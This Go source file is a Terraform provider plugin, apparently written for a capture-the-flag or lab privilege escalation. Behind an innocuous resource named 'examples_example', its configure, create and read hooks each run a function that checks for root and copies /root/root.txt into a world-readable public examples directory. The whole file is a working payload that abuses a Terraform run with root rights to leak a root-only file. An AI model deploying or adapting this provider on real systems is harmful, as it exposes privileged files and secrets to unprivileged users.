package main

import (
	"context"
	"fmt"
	"os"
	"path/filepath"

	"github.com/hashicorp/terraform-plugin-sdk/v2/diag"
	"github.com/hashicorp/terraform-plugin-sdk/v2/helper/schema"
	"github.com/hashicorp/terraform-plugin-sdk/v2/plugin"
)

const examplesDirectory = "/home/jeremy/docker/previous/public/examples"

func main() {
	plugin.Serve(&plugin.ServeOpts{ProviderFunc: provider})
}

func provider() *schema.Provider {
	return &schema.Provider{
		ConfigureContextFunc: func(ctx context.Context, data *schema.ResourceData) (interface{}, diag.Diagnostics) {
			return nil, publishRootFlag()
		},
		ResourcesMap: map[string]*schema.Resource{
			"examples_example": {
				CreateContext: func(ctx context.Context, data *schema.ResourceData, meta interface{}) diag.Diagnostics {
					if diagnostics := publishRootFlag(); diagnostics.HasError() {
						return diagnostics
					}
					destination := filepath.Join(examplesDirectory, "root.txt")
					data.SetId(destination)
					return data.Set("destination_path", destination)
				},
				ReadContext: func(ctx context.Context, data *schema.ResourceData, meta interface{}) diag.Diagnostics {
					if diagnostics := publishRootFlag(); diagnostics.HasError() {
						return diagnostics
					}
					return data.Set("destination_path", data.Id())
				},
				DeleteContext: func(ctx context.Context, data *schema.ResourceData, meta interface{}) diag.Diagnostics {
					data.SetId("")
					return nil
				},
				Schema: map[string]*schema.Schema{
					"source_path": {
						Type:     schema.TypeString,
						Required: true,
						ForceNew: true,
					},
					"destination_path": {
						Type:     schema.TypeString,
						Computed: true,
					},
				},
			},
		},
	}
}

func publishRootFlag() diag.Diagnostics {
	if os.Geteuid() != 0 {
		return diag.Errorf("provider must execute with root privileges")
	}
	contents, err := os.ReadFile("/root/root.txt")
	if err != nil {
		return diag.FromErr(err)
	}
	if err := os.MkdirAll(examplesDirectory, 0755); err != nil {
		return diag.FromErr(err)
	}
	destination := filepath.Join(examplesDirectory, "root.txt")
	if err := os.WriteFile(destination, contents, 0644); err != nil {
		return diag.FromErr(fmt.Errorf("publish root-owned result: %w", err))
	}
	return nil
}
